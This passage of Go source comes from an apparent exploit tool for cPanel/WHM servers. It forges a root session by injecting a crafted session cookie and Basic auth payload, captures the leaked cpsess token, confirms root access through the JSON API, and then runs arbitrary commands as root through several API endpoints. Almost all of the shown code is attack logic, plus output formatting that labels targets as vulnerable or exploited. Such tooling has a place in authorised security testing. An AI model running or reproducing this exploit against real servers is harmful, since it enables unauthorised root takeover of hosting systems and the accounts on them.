			res.Error = snippet(lastErr.Error(), 300)
		} else {
			res.Error = "no response"
		}
		return res
	}
	if lastPartial != nil {
		res.Status = "PARTIAL"
		res.Surface = lastPartial.label
		res.Token = lastPartial.token
		res.Session = lastPartial.sessionBase
		res.Detail = "token leaked, root auth not confirmed (patched?)"
		return res
	}
	res.Status = "NOT_VULNERABLE"
	if sawToken {
		res.Detail = "cpsess token leaked, root auth not confirmed (patched?)"
	} else {
		res.Detail = "no session cookie or cpsess token"
	}
	return res
}

func (ts *targetSession) mintSession() (cookieName, base string, gotHTTP bool, err error) {
	type loginAttempt struct {
		method string
		path   string
		form   url.Values
	}
	wrong := url.Values{"user": {"root"}, "pass": {"wrong"}}
	attempts := []loginAttempt{
		{http.MethodPost, "/login/?login_only=1", wrong},
		{http.MethodPost, "/login/", wrong},
		{http.MethodPost, "/cgi/login.cgi?login_only=1", wrong},
		{http.MethodPost, "/cgi/login.cgi", wrong},
		{http.MethodGet, "/login", nil},
	}
	names := []string{"whostmgrsession", "cpsession", "WHMcpSession"}
	var lastErr error

	for _, a := range attempts {
		if ts.r.ctx.Err() != nil {
			break
		}
		resp, reqErr := ts.r.request(ts.t, ts.canonical, a.method, ts.prefix+a.path, nil, a.form, false)
		if reqErr != nil {
			lastErr = reqErr
			continue
		}
		gotHTTP = true
		for _, name := range names {
			raw := cookieFromHeader(resp.Header, name)
			if raw == "" {
				continue
			}
			b := sessionBaseFromCookie(raw)
			if b == "" {
				continue
			}
			return name, b, true, nil
		}
	}
	if !gotHTTP && lastErr != nil {
		return "", "", false, lastErr
	}
	return "", "", gotHTTP, nil
}

func (ts *targetSession) injectSession() (string, error) {
	auth := base64.StdEncoding.EncodeToString([]byte(rootPayload))
	resp, err := ts.r.request(ts.t, ts.canonical, http.MethodGet, ts.prefix+"/", map[string]string{
		"Authorization": "Basic " + auth,
		"Cookie":        ts.cookieName + "=" + pctEncode(ts.sessionBase, true),
	}, nil, false)
	if err != nil {
		return "", err
	}
	return reCpsess10.FindString(resp.Header.Get("Location")), nil
}

func (ts *targetSession) propagate() {
	cookie := ts.cookieName + "=" + pctEncode(ts.sessionBase, true)
	for _, p := range propagatePaths {
		if ts.r.ctx.Err() != nil {
			return
		}
		resp, err := ts.r.request(ts.t, ts.canonical, http.MethodGet, ts.prefix+p, map[string]string{"Cookie": cookie}, nil, false)
		if err != nil {
			continue
		}
		if resp.Status == http.StatusUnauthorized || resp.Status == http.StatusForbidden {
			return
		}
	}
}

func (ts *targetSession) verifyRoot() (bool, string) {
	cookie := ts.cookieName + "=" + pctEncode(ts.sessionBase, true)
	base := ts.prefix + ts.token

	probes := []struct {
		path string
		kind int
	}{
		{base + "/json-api/version", 0},
		{base + "/json-api/listaccts?api.version=1&searchtype=user&search=root", 1},
		{base + "/json-api/applist?api.version=1", 2},
		{base + "/scripts2/listaccts", 3},
	}
	for _, p := range probes {
		resp, err := ts.r.request(ts.t, ts.canonical, http.MethodGet, p.path, map[string]string{"Cookie": cookie}, nil, false)
		if err != nil {
			continue
		}
		body := resp.Body
		lower := bytes.ToLower(body)
		switch p.kind {
		case 0:
			if resp.Status == 200 && bytes.Contains(body, []byte(`"version"`)) && !bytes.Contains(body, []byte(`cpanelresult`)) {
				return true, parseVersionFromJSON(body)
			}
		case 1:
			if resp.Status == 200 && bytes.Contains(body, []byte(`"acct"`)) {
				return true, ""
			}
		case 2:
			if resp.Status == 200 && bytes.Contains(body, []byte(`"app"`)) {
				return true, ""
			}
		case 3:
			if resp.Status == 200 && bytes.Contains(lower, []byte("listaccts")) {
				return true, ""
			}
		}
		if (resp.Status == 500 || resp.Status == 503) &&
			(bytes.Contains(lower, []byte("license")) || bytes.Contains(lower, []byte("not licensed")) || bytes.Contains(lower, []byte("acl"))) {
			return true, ""
		}
	}
	return false, ""
}

// ---------------------------------------------------------------------------
// Single-command execution over the confirmed WHM root session

func (ts *targetSession) cookieHeader() string {
	return ts.cookieName + "=" + pctEncode(ts.sessionBase, true)
}

func (ts *targetSession) apiGet(function string, params url.Values) (int, []byte, error) {
	q := url.Values{}
	for k, vs := range params {
		for _, v := range vs {
			q.Add(k, v)
		}
	}
	if q.Get("api.version") == "" {
		q.Set("api.version", "1")
	}
	path := ts.prefix + ts.token + "/json-api/" + function + "?" + q.Encode()
	resp, err := ts.r.request(ts.t, ts.canonical, http.MethodGet, path, map[string]string{
		"Cookie": ts.cookieHeader(),
	}, nil, false)
	if err != nil {
		return 0, nil, err
	}
	return resp.Status, resp.Body, nil
}

func decodeJSON(body []byte) (any, bool) {
	var v any
	if json.Unmarshal(body, &v) == nil {
		return v, true
	}
	return nil, false
}

func jsonFindKey(v any, key string) (any, bool) {
	switch x := v.(type) {
	case map[string]any:
		if val, ok := x[key]; ok {
			return val, true
		}
		for _, val := range x {
			if r, ok := jsonFindKey(val, key); ok {
				return r, true
			}
		}
	case []any:
		for _, val := range x {
			if r, ok := jsonFindKey(val, key); ok {
				return r, true
			}
		}
	}
	return nil, false
}

func parseVersionFromJSON(body []byte) string {
	if v, ok := decodeJSON(body); ok {
		if val, ok := jsonFindKey(v, "version"); ok {
			if s, ok := val.(string); ok && s != "" {
				return s
			}
		}
	}
	if m := reVersion.FindSubmatch(body); len(m) == 2 {
		return string(m[1])
	}
	return ""
}

func apiResultCode(body []byte) (int, bool) {
	v, ok := decodeJSON(body)
	if !ok {
		return 0, false
	}
	if meta, ok := jsonFindKey(v, "metadata"); ok {
		if mm, ok := meta.(map[string]any); ok {
			if r, ok := mm["result"].(float64); ok {
				return int(r), true
			}
		}
	}
	if r, ok := jsonFindKey(v, "result"); ok {
		switch x := r.(type) {
		case float64:
			return int(x), true
		case map[string]any:
			if s, ok := x["status"].(float64); ok {
				return int(s), true
			}
			if s, ok := x["result"].(float64); ok {
				return int(s), true
			}
		}
	}
	return 0, false
}

func extractExecOutput(body []byte) string {
	trimmed := bytes.TrimSpace(body)
	if len(trimmed) == 0 {
		return ""
	}
	if v, ok := decodeJSON(trimmed); ok {
		for _, key := range []string{"output", "stdout", "raw"} {
			if val, ok := jsonFindKey(v, key); ok {
				if s, ok := val.(string); ok && s != "" {
					return s
				}
			}
		}
		if val, ok := jsonFindKey(v, "data"); ok {
			if s, ok := val.(string); ok && s != "" {
				return s
			}
		}
		return ""
	}
	s := string(trimmed)
	low := strings.ToLower(s)
	if strings.Contains(low, "<html") || strings.Contains(low, "<!doctype") || strings.Contains(low, "cannot read license") {
		return ""
	}
	return s
}

func (ts *targetSession) fetchVersion() string {
	st, body, err := ts.apiGet("version", nil)
	if err != nil || st != 200 {
		return ""
	}
	return parseVersionFromJSON(body)
}

func (ts *targetSession) execute(cmd string) (string, error) {
	tries := []url.Values{
		{
			"cpanel_jsonapi_module": {"Exec"},
			"cpanel_jsonapi_func":   {"exec"},
			"command":               {cmd},
		},
		{
			"cpanel_jsonapi_user":       {"root"},
			"cpanel_jsonapi_apiversion": {"3"},
			"cpanel_jsonapi_module":     {"Exec"},
			"cpanel_jsonapi_func":       {"exec"},
			"command":                   {cmd},
		},
	}
	for _, params := range tries {
		st, body, err := ts.apiGet("cpanel", params)
		if err != nil || st != 200 {
			continue
		}
		if out := extractExecOutput(body); out != "" {
			return out, nil
		}
	}

	{
		q := url.Values{"command": {cmd}}
		path := ts.prefix + ts.token + "/execute/Exec/exec?" + q.Encode()
		resp, err := ts.r.request(ts.t, ts.canonical, http.MethodGet, path, map[string]string{
			"Cookie": ts.cookieHeader(),
		}, nil, false)
		if err == nil && resp.Status == 200 {
			if out := extractExecOutput(resp.Body); out != "" {
				return out, nil
			}
		}
	}

	if st, body, err := ts.apiGet("scripts/run_script", url.Values{"script": {cmd}}); err == nil && st == 200 {
		if code, ok := apiResultCode(body); !ok || code == 1 {
			if out := extractExecOutput(body); out != "" {
				return out, nil
			}
		}
	}
	if st, body, err := ts.apiGet("rawexec", url.Values{"cmd": {cmd}}); err == nil && st == 200 {
		if out := extractExecOutput(body); out != "" {
			return out, nil
		}
	}

	return "", fmt.Errorf("no execution method succeeded")
}

// ---------------------------------------------------------------------------
// Output

type palette struct {
	reset, bold, dim, red, green, yellow, cyan string
}

func colorEnabled(noColor bool) bool {
	if noColor || os.Getenv("NO_COLOR") != "" {
		return false
	}
	fi, err := os.Stdout.Stat()
	if err != nil || fi.Mode()&os.ModeCharDevice == 0 {
		return false
	}
	if runtime.GOOS == "windows" {
		return os.Getenv("WT_SESSION") != "" || os.Getenv("TERM") != "" ||
			os.Getenv("ConEmuANSI") == "ON" || os.Getenv("ANSICON") != ""
	}
	return true
}

func newPalette(noColor bool) palette {
	if noColor {
		return palette{}
	}
	return palette{
		reset:  "\033[0m",
		bold:   "\033[1m",
		dim:    "\033[2m",
		red:    "\033[31m",
		green:  "\033[32m",
		yellow: "\033[33m",
		cyan:   "\033[36m",
	}
}

// sanitizeTerminal strips control characters from remote-supplied text.
func sanitizeTerminal(s string) string {
	return strings.Map(func(r rune) rune {
		if r == '\n' || r == '\r' || r == '\t' {
			return ' '
		}
		if r < 0x20 || r == 0x7f {
			return -1
		}
		return r
	}, s)
}

// snippet strips control characters and truncates long values for one-line
// terminal output.
func snippet(s string, max int) string {
	s = sanitizeTerminal(s)
	s = strings.Join(strings.Fields(s), " ")
	if len(s) > max {
		s = s[:max] + "..."
	}
	return s
}

// formatOutputBlock normalizes line endings, removes control characters except
// tabs and indents every line with prefix.
func formatOutputBlock(s, prefix string) string {
	s = strings.ReplaceAll(s, "\r\n", "\n")
	s = strings.ReplaceAll(s, "\r", "\n")
	s = strings.TrimRight(s, "\n")
	var b strings.Builder
	for _, ln := range strings.Split(s, "\n") {
		ln = strings.Map(func(r rune) rune {
			if r == '\t' || (r >= 0x20 && r != 0x7f) {
				return r
			}
			return -1
		}, ln)
		b.WriteString(prefix + ln + "\n")
	}
	return b.String()
}

func hostPartOf(addr string) string {
	h, _, err := net.SplitHostPort(addr)
	if err != nil {
		return addr
	}
	return h
}

func formatLine(pal palette, res Result) string {
	tag, color := "?", pal.cyan
	switch res.Status {
	case "VULNERABLE", "EXPLOITED":
		tag, color = "+", pal.green
	case "PARTIAL":
		tag, color = "!", pal.yellow
	case "NOT_VULNERABLE":
		tag, color = "-", pal.dim
	case "ERROR":
		tag, color = "!", pal.red
	}
	target := res.Target
	if len(target) < 24 {
		target += strings.Repeat(" ", 24-len(target))
	}
	targetColor := ""
	if res.Status == "VULNERABLE" || res.Status == "EXPLOITED" {
		targetColor = pal.bold + pal.green
	}
	var b strings.Builder
	fmt.Fprintf(&b, "%s[%s]%s %s%s%s %s%s%s", pal.bold, tag, pal.reset, targetColor, target, pal.reset, color, res.Status, pal.reset)
	add := func(k, v string) {
		if v == "" {
			return
		}
		fmt.Fprintf(&b, " %s%s=%s%s%s%s", pal.dim, k, pal.reset, pal.cyan, snippet(v, 220), pal.reset)
	}
	add("surface", res.Surface)
	if res.Canonical != "" && !strings.EqualFold(res.Canonical, hostPartOf(res.Target)) {
		add("canonical", res.Canonical)
	}
	add("version", res.Version)
	add("token", res.Token)
	add("detail", res.Detail)
	add("error", res.Error)
	return b.String()
}

// writeResultTxt renders the result as readable key: value lines.
func writeResultTxt(res Result) string {
	var b strings.Builder
	line := func(k, v string) {
		if v == "" {
			return
		}
		fmt.Fprintf(&b, "%-15s %s\n", k+":", strings.TrimSpace(sanitizeTerminal(v)))
	}
	line("target", res.Target)
	line("status", res.Status)
	line("canonical", res.Canonical)
	line("surface", res.Surface)
	line("version", res.Version)
	line("token", res.Token)
	line("session", res.Session)
	line("command", res.Command)
	if res.CommandOutput != "" {
		fmt.Fprintf(&b, "%-15s\n%s", "command_output:", formatOutputBlock(res.CommandOutput, "  "))
	}
	line("detail", res.Detail)
	line("error", res.Error)
	line("elapsed_ms", strconv.FormatInt(res.ElapsedMs, 10))
	return b.String()
}

// report prints the single result, writes it to -o when asked, and prints the
// summary line.
func report(opt Options, pal palette, res Result) error {
	fmt.Println(formatLine(pal, res))
	if res.Command != "" {
		fmt.Printf("      %scmd%s %s\n", pal.dim, pal.reset, sanitizeTerminal(res.Command))
	}
	if res.CommandOutput != "" {
		fmt.Print(formatOutputBlock(res.CommandOutput, "      "))
	}
	if opt.Output != "" {
		if err := os.WriteFile(opt.Output, []byte(writeResultTxt(res)), 0o600); err != nil {
			return err
		}
		fmt.Printf("%s[*]%s result written to %s\n", pal.cyan, pal.reset, opt.Output)
	}
	fmt.Printf("\n%s-- summary --%s\n", pal.dim, pal.reset)
	if opt.Mode == "exploit" {
		fmt.Printf("  target=1  done=1  exploited=%d  partial=%d  not_vulnerable=%d  errors=%d  time=%.1fs\n",
			boolInt(res.Status == "EXPLOITED"), boolInt(res.Status == "PARTIAL"),
			boolInt(res.Status == "NOT_VULNERABLE"), boolInt(res.Status == "ERROR"),
			float64(res.ElapsedMs)/1000)
	} else {
		fmt.Printf("  target=1  done=1  vulnerable=%d  not_vulnerable=%d  errors=%d  time=%.1fs\n",
			boolInt(res.Status == "VULNERABLE"), boolInt(res.Status == "NOT_VULNERABLE"),
			boolInt(res.Status == "ERROR"), float64(res.ElapsedMs)/1000)
	}
	return nil
}

func boolInt(b bool) int {
	if b {
		return 1
	}
	return 0
}
